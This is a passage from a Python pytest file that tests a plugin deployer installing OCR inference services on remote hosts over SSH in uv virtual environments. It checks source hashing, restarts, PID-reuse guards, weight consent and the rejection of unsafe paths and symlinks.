        "Path(os.environ['YOAO_PLUGIN_DATA_DIR'], 'inner-pid').write_text(str(os.getpid()))\n"
        "signal.alarm(30)\nsignal.pause()\n"
    )
    manifest = _sample_oci_manifest_dict()
    runtime = {
        "execution_mode": "uv_venv",
        "os": "linux",
        "arch": "amd64",
        "device": device,
        "entrypoint": ["python", "serve.py", "--workers", "1"],
        "extras": [device],
        "gpu_memory_mb": 1024 if device == "cuda" else 0,
        "capabilities": ["inference", "ocr", "managed_models"],
        "managed_model_compatibility": [
            {"runtime_device": device, "framework": "ocr", "format": None}
        ],
    }
    if planned:
        asset = {"path": "models/ocr.onnx", "size_bytes": 4, "sha256": "b" * 64}
        runtime["weight_plan"] = {
            "weights": [
                {
                    **asset,
                    "id": "ocr",
                    "license": "Apache-2.0",
                    "redistributable": True,
                    "auth_scope": "public",
                    "source_url": "https://models.example.org/ocr.onnx",
                }
            ],
            "selections": [
                {
                    "model_id": "rapidocr-ppv4",
                    "variants": {"version": "v1"},
                    "asset_free": False,
                    "assets": [asset],
                }
            ],
        }
    elif device == "cuda":
        runtime["asset_manifest_sha256"] = "2" * 64
    manifest["extension"]["runtime_targets"] = [runtime]
    (source / "manifest.json").write_text(json.dumps(manifest))
    wheel = source / "device_backend-1.0-py3-none-any.whl"
    info = "device_backend-1.0.dist-info"
    with ZipFile(wheel, "w") as archive:
        records = []
        for path, body in {
            "device_backend.py": f"DEVICE = {device!r}\n",
            f"{info}/METADATA": "Metadata-Version: 2.1\nName: device-backend\nVersion: 1.0\n",
            f"{info}/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
        }.items():
            archive.writestr(path, body)
            digest = base64.urlsafe_b64encode(hashlib.sha256(body.encode()).digest())
            records.append(f"{path},sha256={digest.decode().rstrip('=')},{len(body)}\n")
        archive.writestr(f"{info}/RECORD", "".join(records) + f"{info}/RECORD,,\n")
    (source / "pyproject.toml").write_text(
        '[project]\nname = "rapidocr"\nversion = "1.2.0"\nrequires-python = ">=3.10"\n'
        f'[project.optional-dependencies]\n{device} = ["device-backend"]\n'
        f'[tool.uv.sources]\ndevice-backend = {{path = "{wheel.name}"}}\n'
    )
    subprocess.run(
        ["uv", "lock", "--offline", "--no-python-downloads"],
        cwd=source,
        env={"PATH": os.environ["PATH"], "HOME": str(root)},
        capture_output=True,
        check=True,
        timeout=10,
    )
    return source


def test_runner_ssh_uv_venv_real_entrypoint_venv_reuse_pid_guard_and_directional_return_probe(
    tmp_path: Path,
    uv_ssh,
) -> None:
    from yoao._plugin_uv import compute_source_tree_sha256

    store = PluginDeployJobStore(tmp_path / "queue")
    plugins_api = _FakePluginsApi()
    fp = f"SHA256:{'D' * 43}"
    source = _ssh_uv_project(tmp_path / "authorized")
    digest = compute_source_tree_sha256(source)
    uv_remote_node_id = str(uuid.uuid4())
    runner = runner_mod.PluginDeployerRunner(
        deployment="local",
        api_url="http://127.0.0.1:8000",
        state_root=tmp_path / "runner-uv-state",
        allowed_build_roots=[str(source.parent)],
        allowed_image_hosts=["ghcr.io"],
        docker_network="yoao-plugins",
        allowed_ports=[18100],
        store=store,
        api_client=SimpleNamespace(plugins=plugins_api),
        api_token="runner-api-tok",
        runtime=MagicMock(),
        retirement_checker=lambda _id: None,
        ssh_credential_consumer=lambda nid, **kw: {
            "remote_node_id": nid,
            "auth_method": "private_key",
            "ssh_private_key": "paired-uv-private-key",
        },
        ssh_client_factory=lambda **_kw: uv_ssh,
        remote_endpoint_prober=lambda _h, _p, _t: (
            {"ready": True, "compute": {"effective_device": "cpu"}},
            {},
        ),
    )
    runner.write_heartbeat()

    j_uv = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "manual_catalog_id": "yoao.ocr.rapidocr",
            "name": "remote-uv-ocr",
            "remote_node_id": uv_remote_node_id,
            "ssh_host": "192.168.10.60",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "uv_venv",
            "local_source": {"path": str(source), "source_tree_sha256": digest},
            "approved_source_snapshot": True,
            "host_port": 8006,
            "source_tier": "third_party",
            "catalog_verified_official": False,
            "catalog_expected_identity": {
                "expected_plugin_ids": ["yoao.ocr.rapidocr"],
                "expected_target_device": "cpu",
                "expected_execution_mode": "uv_venv",
            },
            "offline": True,
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(j_uv["id"])
    done_uv = runner.poll_once()
    assert done_uv is not None and done_uv["status"] == "succeeded", done_uv
    uv_res = done_uv["result"]
    inst_id = uv_res["installation_id"]
    assert uv_res["rebuilt_venv"] is True
    assert uv_res["launch_generation"] == 1
    assert uv_res["entrypoint"] == ["python", "serve.py", "--workers", "1"]
    assert uv_res["source_tree_sha256"] == digest
    assert uv_res["selected_extras"] == ["cpu"]
    assert uv_res["source_tier"] == "third_party"
    assert uv_res["python_version"]
    remote_state = uv_ssh.root / inst_id
    assert (
        next(
            (remote_state / "venv").glob("lib/python*/site-packages/device_backend.py")
        ).read_text()
        == "DEVICE = 'cpu'\n"
    )
    source.rename(source.with_name("moved"))
    assert uv_res["trial_ready"] is False
    assert uv_res["failed_direction"] == "remote_to_platform"

    j_restart = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": uv_remote_node_id,
            "expected_revision": 2,
            "ssh_host": "192.168.10.60",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "uv_venv",
            "operation": "restart",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(j_restart["id"])
    done_restart = runner.poll_once()
    assert done_restart is not None and done_restart["status"] == "succeeded", (
        done_restart
    )
    assert done_restart["result"]["launch_generation"] == 2
    assert done_restart["result"]["rebuilt_venv"] is False

    receipt_path = runner.state_root / inst_id / "receipt.json"
    receipt = json.loads(receipt_path.read_bytes())
    pid = receipt["launch"]["pid"]
    wrong = {**receipt, "launch": {**receipt["launch"], "start_ticks": "0"}}
    receipt_path.write_text(json.dumps(wrong))
    j_pid_reuse = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": uv_remote_node_id,
            "expected_revision": 5,
            "ssh_host": "192.168.10.60",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "uv_venv",
            "operation": "uninstall",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(j_pid_reuse["id"])
    reuse_fail = runner.poll_once()
    assert reuse_fail is not None and reuse_fail["status"] == "failed"
    assert "pid_reused" in (reuse_fail["error"] or "")
    assert "拒绝误杀无关进程" in (reuse_fail["error"] or "")
    assert Path(f"/proc/{pid}").exists()

    receipt_path.write_text(json.dumps(receipt))
    j_uv_uninst = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": uv_remote_node_id,
            "ssh_host": "192.168.10.60",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "uv_venv",
            "operation": "uninstall",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(j_uv_uninst["id"])
    done_uv_uninst = runner.poll_once()
    assert done_uv_uninst is not None and done_uv_uninst["status"] == "succeeded", (
        done_uv_uninst
    )
    assert done_uv_uninst["result"]["status"] == "retired"
    assert not remote_state.exists()
    assert plugins_api.get(inst_id).installation.status == "retired"


@pytest.fixture
def uv_ssh(tmp_path: Path):
    """Execute the deployer's actual shell commands inside a disposable SSH home."""
    from os import defpath
    from subprocess import PIPE, Popen

    home = tmp_path / "ssh home"
    root = home / ".local/share/yoao/plugins/instances"
    root.mkdir(parents=True)
    tools = home / ".local/bin"
    tools.mkdir()
    (tools / "python3").symlink_to(Path(sys.executable).resolve())
    if uv := shutil.which("uv"):
        (tools / "uv").symlink_to(uv)
    commands = []
    with ExitStack() as stack:

        def exec_command(command, timeout):
            commands.append(command)
            proc = stack.enter_context(
                Popen(
                    ["/bin/sh", "-c", command],
                    cwd=home,
                    env={"HOME": str(home), "PATH": f"{tools}:{defpath}"},
                    stdin=PIPE,
                    stdout=PIPE,
                    stderr=PIPE,
                )
            )
            proc.stdin.channel = SimpleNamespace(shutdown_write=proc.stdin.close)
            proc.stdout.channel = SimpleNamespace(
                recv_exit_status=lambda: proc.wait(timeout=min(10, timeout))
            )
            return proc.stdin, proc.stdout, proc.stderr

        yield SimpleNamespace(
            exec_command=exec_command, root=root, commands=commands, close=stack.close
        )


def _installed_uv_state(client, installation_id: str) -> Path:
    import httpx

    state = client.root / installation_id
    (state / "data").mkdir(parents=True)
    env = state / "venv"
    venv.EnvBuilder(symlinks=True).create(env)
    site = next(env.glob("lib/python*/site-packages"))
    (site / "httpx.pth").write_text(f"{Path(httpx.__file__).parents[1]}\n")
    (env / ".yoao-lock-sha256").write_text("a" * 64)
    return state


def test_remote_uv_preview_uses_installed_python_not_login_default(
    uv_ssh, tmp_path: Path
) -> None:
    from yoao._plugin_uv import compute_source_tree_sha256

    source = _ssh_uv_project(tmp_path / "controlled")
    tools = uv_ssh.root.parents[3] / "bin"
    (tools / "python3").unlink()
    (tools / "python3").write_text("#!/bin/sh\nexit 1\n")
    (tools / "python3").chmod(0o755)
    (tools / f"python3.{sys.version_info.minor}").symlink_to(sys.executable)
    facts = plugin_ssh_deployer.RemoteHostFacts("amd64", False, True, 1000, [], False)
    preview = plugin_ssh_deployer.inspect_remote_uv_local_source(
        uv_ssh,
        local_source={"path": str(source)},
        allowed_build_roots=[str(source.parent)],
        target=facts.to_target_machine_spec(execution_mode="uv_venv"),
    )
    assert preview.source_tree_sha256 == compute_source_tree_sha256(source)


def test_remote_uv_source_preview_and_stage_check_policy_and_snapshot(
    uv_ssh,
    tmp_path: Path,
) -> None:
    from yoao._plugin_uv import compute_source_tree_sha256

    ssh = plugin_ssh_deployer
    source = _ssh_uv_project(tmp_path / "controlled")
    facts = ssh.RemoteHostFacts("amd64", False, True, 1000, [], False)
    target = facts.to_target_machine_spec(execution_mode="uv_venv")
    git = {
        "repo": "YOAO-Labs/YOAO-Plugins",
        "subdir": "plugin",
        "commit_sha": "1" * 40,
        "ref": "main",
    }
    for repo, hosts in (("file:///tmp/repo", ["github.com"]), (git["repo"], [])):
        with pytest.raises(ssh.SshDeployError):
            ssh.stage_remote_uv_source_snapshot(
                uv_ssh,
                installation_id="ocr",
                git_source={**git, "repo": repo},
                allowed_git_hosts=hosts,
            )
    assert not uv_ssh.commands
    for roots in ([], ["/"], [str(tmp_path / "other")]):
        with pytest.raises(ssh.SshDeployError):
            ssh.inspect_remote_uv_local_source(
                uv_ssh,
                local_source={"path": str(source)},
                allowed_build_roots=roots,
                target=target,
            )
    roots = [str(source.parent)]
    local = {"path": str(source)}
    with pytest.raises(ssh.SshDeployError, match="source_tree_sha256"):
        ssh.stage_remote_uv_source_snapshot(
            uv_ssh,
            installation_id="ocr",
            local_source=local,
            allowed_build_roots=roots,
        )
    preview = ssh.inspect_remote_uv_local_source(
        uv_ssh,
        local_source=local,
        allowed_build_roots=roots,
        target=target,
    )
    assert preview.source_tree_sha256 == compute_source_tree_sha256(source)
    assert preview.selected_extras == ("cpu",)
    assert preview.python_requirement == ">=3.10"
    assert preview.manifest.entrypoint == ["python", "serve.py", "--workers", "1"]
    assert not list(uv_ssh.root.iterdir())
    local["source_tree_sha256"] = preview.source_tree_sha256
    args = {
        "installation_id": "ocr",
        "local_source": local,
        "allowed_build_roots": roots,
    }
    (source / "extra.py").write_text("changed\n")
    with pytest.raises(ssh.SshDeployError):
        ssh.stage_remote_uv_source_snapshot(uv_ssh, **args)
    (source / "extra.py").unlink()
    (source / "link").symlink_to(source / "serve.py")
    with pytest.raises(ssh.SshDeployError):
        ssh.stage_remote_uv_source_snapshot(uv_ssh, **args)
    (source / "link").unlink()
    assert not list(uv_ssh.root.iterdir())
    snapshot, tree = ssh.stage_remote_uv_source_snapshot(uv_ssh, **args)
    assert tree == preview.source_tree_sha256
    assert Path(snapshot) == uv_ssh.root / "ocr/source"
    with pytest.raises(ssh.SshDeployError):
        ssh.stage_remote_uv_source_snapshot(uv_ssh, **args)
    with pytest.raises(ssh.SshDeployError):
        ssh.inspect_remote_uv_package(
            uv_ssh,
            package_path=snapshot,
            target=facts.to_target_machine_spec(
                device="cuda", execution_mode="uv_venv"
            ),
        )
    (Path(snapshot) / "uv.lock").write_text("invalid")
    with pytest.raises(ssh.SshDeployError, match="source_tree_sha256"):
        ssh.inspect_remote_uv_package(uv_ssh, package_path=snapshot, target=target)
    ssh.remove_remote_uv_snapshot(uv_ssh, installation_id="ocr")
    ssh.remove_remote_uv_snapshot(uv_ssh, installation_id="ocr")
    assert source.exists() and not list(uv_ssh.root.iterdir())


def test_remote_uv_offline_preview_and_staging_reject_invalid_bundle(
    uv_ssh,
    tmp_path: Path,
) -> None:
    ssh = plugin_ssh_deployer
    facts = ssh.RemoteHostFacts("amd64", False, True, 1000, [], False)
    target = facts.to_target_machine_spec(execution_mode="uv_venv")
    archive = tmp_path / "source.tar.gz"
    archive.write_bytes(b"invalid")
    with pytest.raises(ssh.SshDeployError):
        ssh.inspect_remote_uv_local_source(
            uv_ssh,
            local_source={"path": str(archive), "offline_bundle": True},
            allowed_build_roots=[str(tmp_path)],
            target=target,
        )
    with pytest.raises(ssh.SshDeployError):
        ssh.stage_remote_uv_source_snapshot(
            uv_ssh,
            installation_id="ocr",
            allowed_build_roots=[str(tmp_path)],
            local_source={
                "path": str(archive),
                "source_tree_sha256": "a" * 64,
                "offline_bundle_sha256": hashlib.sha256(
                    archive.read_bytes()
                ).hexdigest(),
            },
            target=target,
        )
    assert archive.read_bytes() == b"invalid"
    assert not list(uv_ssh.root.iterdir())


def test_remote_uv_legacy_rollback_requires_existing_matching_environment(
    uv_ssh,
    tmp_path: Path,
) -> None:
    ssh = plugin_ssh_deployer
    state = _installed_uv_state(uv_ssh, "ocr")
    package = tmp_path / "installed"
    package.mkdir()
    lock = package / "uv.lock"
    lock.write_bytes(b"previous lock")
    digest = hashlib.sha256(lock.read_bytes()).hexdigest()
    marker = state / "venv/.yoao-lock-sha256"
    marker.write_text(digest)
    script = package / "serve.py"
    script.write_bytes(b"print('ready')\n")
    entry_digest = hashlib.sha256(
        b'["python","serve.py"]\0serve.py\0' + script.read_bytes()
    )
    receipt = {
        "runtime_mode": "uv_venv",
        "installation_id": "ocr",
        "package_path": str(package),
        "venv_path": str(state / "venv"),
        "python_executable": str(state / "venv/bin/python"),
        "lockfile_path": str(lock),
        "lockfile_sha256": digest,
        "entrypoint": ["python", "serve.py"],
        "entrypoint_sha256": entry_digest.hexdigest(),
        "host_port": 8799,
    }
    (state / "launch-meta.json").write_text(json.dumps(receipt))
    ssh.inspect_remote_legacy_uv(uv_ssh, installation_id="ocr", receipt=receipt)
    for path in (lock, script, marker):
        original = path.read_bytes()
        path.write_bytes(b"changed")
        with pytest.raises(ssh.SshDeployError):
            ssh.inspect_remote_legacy_uv(uv_ssh, installation_id="ocr", receipt=receipt)
        path.write_bytes(original)
    shutil.rmtree(state / "venv")
    with pytest.raises(ssh.SshDeployError):
        ssh.inspect_remote_legacy_uv(uv_ssh, installation_id="ocr", receipt=receipt)
    assert not (state / "venv").exists()


@pytest.mark.parametrize("planned", [True, False])
def test_remote_uv_launch_and_restart_preserve_target_asset_identity(
    uv_ssh, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, planned: bool
) -> None:
    ssh = plugin_ssh_deployer
    source = _ssh_uv_project(tmp_path / "approved", device="cuda", planned=planned)
    facts = ssh.RemoteHostFacts("amd64", False, True, 1000, [], False)
    monkeypatch.setattr(ssh, "inspect_remote_host", lambda *a, **kw: facts)
    target = facts.to_target_machine_spec(device="cuda", execution_mode="uv_venv")
    local = {"path": str(source)}
    roots = [str(source.parent)]
    preview = ssh.inspect_remote_uv_local_source(
        uv_ssh,
        local_source=local,
        allowed_build_roots=roots,
        target=target,
    )
    local["source_tree_sha256"] = preview.source_tree_sha256
    snapshot, _ = ssh.stage_remote_uv_source_snapshot(
        uv_ssh,
        installation_id="ocr",
        local_source=local,
        allowed_build_roots=roots,
    )
    state = uv_ssh.root / "ocr"
    manifest = preview.manifest
    spec = {
        "package_path": snapshot,
        "host_port": 8799,
        "gpu_uuid": "GPU-00000000-0000-0000-0000-000000000001",
        "registry_id": "remote",
        "auth_token": "test-token",
        "offline": True,
    }
    launch = ssh.deploy_remote_uv(uv_ssh, installation_id="ocr", facts=facts, **spec)
    try:
        for generation in (1, 2):
            if generation == 2:
                launch = ssh.manage_remote_instance(
                    uv_ssh,
                    runtime_mode="uv_venv",
                    installation_id="ocr",
                    operation="restart",
                    expected_process=launch,
                    restart_spec={**spec, "manifest": manifest},
                )
            environ = Path(f"/proc/{launch['pid']}/environ").read_text()
            env = dict(line.split("=", 1) for line in environ.split("\0") if line)
            assert env["YOAO_PLUGIN_EXECUTION_MODE"] == "uv_venv"
            assert env["YOAO_PLUGIN_LOCKFILE"] == "uv.lock"
            assert env["YOAO_PLUGIN_DATA_DIR"] == str(state / "data")
            assert env["YOAO_PLUGIN_REGISTRY_ID"] == "remote"
            assert env["YOAO_PLUGIN_ID"] == "yoao.ocr.rapidocr"
            assert env["YOAO_PLUGIN_VERSION"] == "1.2.0"
            assert env["YOAO_PLUGIN_DEVICE"] == "cuda:0"
            assert env["CUDA_VISIBLE_DEVICES"] == spec["gpu_uuid"]
            assert Path(env["YOAO_PLUGIN_TOKEN_FILE"]).read_text() == "test-token"
            assert "YOAO_PLUGIN_AUTH_TOKEN_FILE" not in env
            assert "ROUTE_CONTROL_TOKEN_FILE" not in env
            observed = json.loads(env["YOAO_PLUGIN_MANAGED_MODEL_COMPATIBILITY"])
            assert observed == [
                {"runtime_device": "cuda", "framework": "ocr", "format": None}
            ]
            assert env["YOAO_PLUGIN_ASSET_MANIFEST_SHA256"] == (
                manifest.asset_manifest_sha256 if planned else "2" * 64
            )
            assert launch["selected_extras"] == ["cuda"]
            assert launch["source_tree_sha256"] == preview.source_tree_sha256
            inner_pid = state / "data/inner-pid"
            for _ in range(100):
                if inner_pid.exists() and inner_pid.stat().st_size:
                    break
                time.sleep(0.02)
            assert launch["sandbox_pid"] == int(inner_pid.read_text())
            assert launch["sandbox_pid"] != launch["pid"]
            inner_pid.unlink()
            assert launch["rebuilt_venv"] is (generation == 1)
            assert launch["python_version"]
            assert not any("test-token" in cmd for cmd in uv_ssh.commands)
            models = state / "data/models"
            if generation == 1:
                assert not models.exists()
                models.mkdir()
                (models / "prepared").write_bytes(b"prepared model")
            else:
                assert (models / "prepared").read_bytes() == b"prepared model"
        with pytest.raises(ssh.SshDeployError):
            ssh.remove_remote_uv_snapshot(uv_ssh, installation_id="ocr")
        for override in (
            {"device": "cpu"},
            {"selected_extras": []},
            {"entrypoint_sha256": "f" * 64},
        ):
            with pytest.raises(ssh.SshTargetIdentityMismatchError):
                ssh.manage_remote_instance(
                    uv_ssh,
                    runtime_mode="uv_venv",
                    installation_id="ocr",
                    operation="restart",
                    expected_process=launch,
                    restart_spec={**spec, **override},
                )
        (state / "source/other.py").write_text("changed\n")
        with pytest.raises(ssh.SshDeployError, match="source_tree_sha256"):
            ssh.manage_remote_instance(
                uv_ssh,
                runtime_mode="uv_venv",
                installation_id="ocr",
                operation="restart",
                expected_process=launch,
                restart_spec=spec,
            )
        assert Path(f"/proc/{launch['pid']}").exists()
    finally:
        ssh.manage_remote_instance(
            uv_ssh,
            runtime_mode="uv_venv",
            installation_id="ocr",
            operation="uninstall",
            expected_process=launch,
        )


def test_remote_uv_weights_enforce_consent_on_hits_and_release_only_removed_owner(
    uv_ssh,
) -> None:
    from http.server import BaseHTTPRequestHandler, HTTPServer
    from threading import Thread

    from yoao.plugin_artifact_cache import PluginArtifactCache, WeightArtifactSpec

    ssh = plugin_ssh_deployer
    first = _installed_uv_state(uv_ssh, "one")
    second = _installed_uv_state(uv_ssh, "two")
    body = b"selected model"
    requests = []

    class Origin(BaseHTTPRequestHandler):
        def do_GET(self):
            requests.append(self.path)
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    with HTTPServer(("127.0.0.1", 0), Origin) as origin:
        worker = Thread(target=origin.serve_forever, args=(0.02,))
        worker.start()
        weight = WeightArtifactSpec(
            id="detector",
            path="models/detector/model.onnx",
            sha256=hashlib.sha256(body).hexdigest(),
            size_bytes=len(body),
            source_url=f"http://127.0.0.1:{origin.server_port}/detector?token=private",
            auth_scope="detector:read",
            license="test-terms",
        )
        args = {
            "plugin_id": "yoao.ocr.rapidocr",
            "plugin_version": "1.2.0",
            "weights": [weight.to_dict()],
            "caller_auth_scopes": ["detector:read"],
            "accepted_licenses": ["test-terms"],
        }
        try:
            prepare = ssh.prepare_remote_uv_weights
            assert prepare(uv_ssh, installation_id="one", **args) == 0
            assert (first / "data" / weight.path).read_bytes() == body
            for denied in (
                {"accepted_licenses": ["wrong"]},
                {"caller_auth_scopes": []},
            ):
                with pytest.raises(ssh.SshDeployError):
                    prepare(uv_ssh, installation_id="two", **(args | denied))
                assert not (second / "data" / weight.path).exists()
            token = second / "data/token"
            token.write_bytes(b"preserve")
            target = second / "data" / weight.path
            target.parent.mkdir(parents=True)
            target.symlink_to(token)
            with pytest.raises(ssh.SshDeployError):
                prepare(uv_ssh, installation_id="two", **args)
            assert token.read_bytes() == b"preserve"
            target.unlink()
            assert prepare(uv_ssh, installation_id="two", **args) == 1
        finally:
            origin.shutdown()
            worker.join()
    assert requests == ["/detector?token=private"]
    assert all(
        text not in command
        for command in uv_ssh.commands
        for text in ("token=private", "test-terms", "detector:read")
    )
    cache = PluginArtifactCache(uv_ssh.root.parent / "weights")
    assert cache.ref_count(weight.sha256) == 2
    for owner in ("one", "two"):
        ssh.manage_remote_instance(
            uv_ssh,
            runtime_mode="uv_venv",
            installation_id=owner,
            operation="uninstall",
        )
        if owner == "one":
            assert not first.exists()
            assert (second / "data" / weight.path).read_bytes() == body
            assert set(cache.list_owner_refs()) == {"installation:two"}
    assert not cache.blob_path(weight.sha256).exists()


def test_remote_uv_weights_reject_unsafe_installation_paths(uv_ssh) -> None:
    ssh = plugin_ssh_deployer
    args = {
        "plugin_id": "yoao.ocr.rapidocr",
        "plugin_version": "1.2.0",
        "weights": [{"id": "det", "path": "models/det", "sha256": "a" * 64}],
        "caller_auth_scopes": [],
        "accepted_licenses": ["Apache-2.0"],
    }
    with pytest.raises(ssh.SshDeployError):
        ssh.prepare_remote_uv_weights(uv_ssh, installation_id="../other", **args)
    assert not uv_ssh.commands
    state = _installed_uv_state(uv_ssh, "ocr")
    (uv_ssh.root / "alias").symlink_to(state)
    with pytest.raises(ssh.SshDeployError):
        ssh.prepare_remote_uv_weights(uv_ssh, installation_id="alias", **args)
    assert not (uv_ssh.root.parent / "weights").exists()


def test_reconcile_lost_ssh_receipt_strictly_by_job_id_and_launch_identity(
    tmp_path: Path,
) -> None:
    store = PluginDeployJobStore(tmp_path / "queue")
    plugins_api = _FakePluginsApi()
    fp = f"SHA256:{'E' * 43}"
    image_ref = f"ghcr.io/yoao-labs/rapidocr-cpu@sha256:{'d' * 64}"
    img_id = f"sha256:{'3' * 64}"
    real_cid = "9" * 64
    manifest = PluginManifest.model_validate(
        _sample_manifest_dict(execution_mode="container", artifact=image_ref)
    )
    from yoao.contracts.inference.plugin import (
        PluginResourceBinding,
        PreparePluginInstallation,
    )

    binding = PluginResourceBinding(
        gpu_resource_id=None,
        physical_gpu_uuid=None,
        logical_device="cpu",
    )
    prepared = plugins_api.prepare(
        PreparePluginInstallation(
            installation_id=uuid.uuid4(),
            name="lost-receipt-ocr",
            url="http://192.168.10.70:8007",
            auth_token="t" * 64,
            manifest=manifest,
            resource=binding,
        )
    )
    inst_id = str(prepared.installation.installation_id)
    reg_id = str(prepared.registry_id)

    remote_meta = {
        "job_id": "wrong-foreign-job",
        "installation_id": inst_id,
        "registry_id": reg_id,
        "runtime_mode": "container",
        "container_id": real_cid,
        "image_id": img_id,
        "image_ref": image_ref,
    }

    def _reconcile_ssh_handler(cmd: str, _c: _FakeSshClient) -> tuple[int, str, str]:
        if "cat " in cmd and "launch-meta.json" in cmd:
            return 0, json.dumps(remote_meta) + "\n", ""
        if "docker inspect --format" in cmd:
            return (
                0,
                f"{remote_meta['container_id']}|{img_id}|true|{remote_meta['job_id']}|{inst_id}|{reg_id}\n",
                "",
            )
        return 0, "", ""

    reconcile_node_id = str(uuid.uuid4())
    runner = runner_mod.PluginDeployerRunner(
        deployment="local",
        api_url="http://192.168.10.1:8000",
        state_root=tmp_path / "runner-reconcile",
        allowed_image_hosts=["ghcr.io"],
        docker_network="yoao-plugins",
        allowed_ports=[18100],
        store=store,
        api_client=SimpleNamespace(plugins=plugins_api),
        api_token="runner-tok",
        runtime=MagicMock(),
        ssh_credential_consumer=lambda nid, **kw: {
            "remote_node_id": nid,
            "auth_method": "private_key",
            "ssh_private_key": "paired-reconcile-key",
        },
        ssh_client_factory=lambda **_kw: _FakeSshClient(_reconcile_ssh_handler),
        remote_endpoint_prober=lambda _h, _p, _t: (
            {"ready": True, "compute": {"effective_device": "cpu"}},
            {},
        ),
    )
    runner.write_heartbeat()

    orig_job = store.reserve(
        action="deploy_inference_ssh",
        payload={
            "name": "lost-receipt-ocr",
            "remote_node_id": reconcile_node_id,
            "ssh_host": "192.168.10.70",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "image": image_ref,
            "host_port": 8007,
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(orig_job["id"])
    claimed = store.claim_next_job(deployment="local", runner_id=runner.runner_id)
    assert claimed is not None
    store.append_progress(
        job_id=orig_job["id"],
        deployment="local",
        runner_id=runner.runner_id,
        phase="activating",
        message="Runner interrupted after remote launch",
        kind="error",
        status="interrupted",
        uncertain=True,
    )

    runner.recover()
    assert store.read(f"{orig_job['id']}.json")["requires_inspection"] is True

    state_dir = runner.state_root / inst_id
    state_dir.mkdir(mode=0o700, parents=True)
    ssh_target = {
        "installation_id": inst_id,
        "remote_node_id": reconcile_node_id,
        "ssh_host": "192.168.10.70",
        "ssh_port": 22,
        "ssh_username": "ubuntu",
        "expected_host_key_fingerprint": fp,
        "auth_method": "private_key",
        "runtime_mode": "container",
        "host_port": 8007,
    }
    runner._save_uv_receipt(
        state_dir,
        {
            "delivery_mode": "ssh",
            "execution_mode": "container",
            "job_id": orig_job["id"],
            "install_job_id": orig_job["id"],
            "pending_start_job_id": orig_job["id"],
            "verified_image_id": img_id,
            "installation_id": inst_id,
            "registry_id": reg_id,
            "phase": "requires_inspection",
            "launch_attempted": True,
            "requires_inspection": True,
            "host_port": 8007,
            "token": "t" * 64,
            "image": image_ref,
            "resource": binding.model_dump(mode="json"),
            "ssh_target": ssh_target,
        },
    )
    runner._save_ssh_target_mapping(inst_id, ssh_target)
    runner.write_heartbeat()

    j_bad = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": reconcile_node_id,
            "reconcile_job_id": orig_job["id"],
            "ssh_host": "192.168.10.70",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "operation": "recover",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(j_bad["id"])
    rejected_foreign = runner.poll_once()
    assert rejected_foreign is not None and rejected_foreign["status"] == "failed"
    assert "拒绝接管" in (rejected_foreign["error"] or "")
    assert plugins_api.get(inst_id).installation.status == "prepared"
    assert store.read(f"{orig_job['id']}.json")["requires_inspection"] is True

    remote_meta["job_id"] = orig_job["id"]
    j_good = store.reserve(
        action="manage_inference_ssh",
        payload={
            "installation_id": inst_id,
            "remote_node_id": reconcile_node_id,
            "reconcile_job_id": orig_job["id"],
            "ssh_host": "192.168.10.70",
            "ssh_port": 22,
            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "operation": "recover",
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(j_good["id"])
    reconciled_done = runner.poll_once()
    assert reconciled_done is not None and reconciled_done["status"] == "succeeded"
    assert plugins_api.get(inst_id).installation.status == "active"
    assert store.read(f"{orig_job['id']}.json")["requires_inspection"] is False


def test_ssh_http_routes_keep_secrets_off_disk_reject_fabricated_ids_and_block_metadata(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    queue_dir = tmp_path / "queue"
    store = PluginDeployJobStore(queue_dir)
    managed_inst_id = str(uuid.uuid4())
    paired_node_id = uuid.uuid4()
    meta_node_id = uuid.uuid4()
    fp_value = "SHA256:" + "A" * 43
    _, secret_priv, _, _ = generate_node_ed25519_keypair(paired_node_id, 1)
    store.record_node_heartbeat(
        {
            "deployment": "local",
            "runner_id": "runner-local-1",
            "endpoint_host": "127.0.0.1",
            "allowed_image_hosts": ["ghcr.io"],
            "docker_network": "yoao-plugins",
            "allowed_ports": [18100],
            "available_gpus": [],
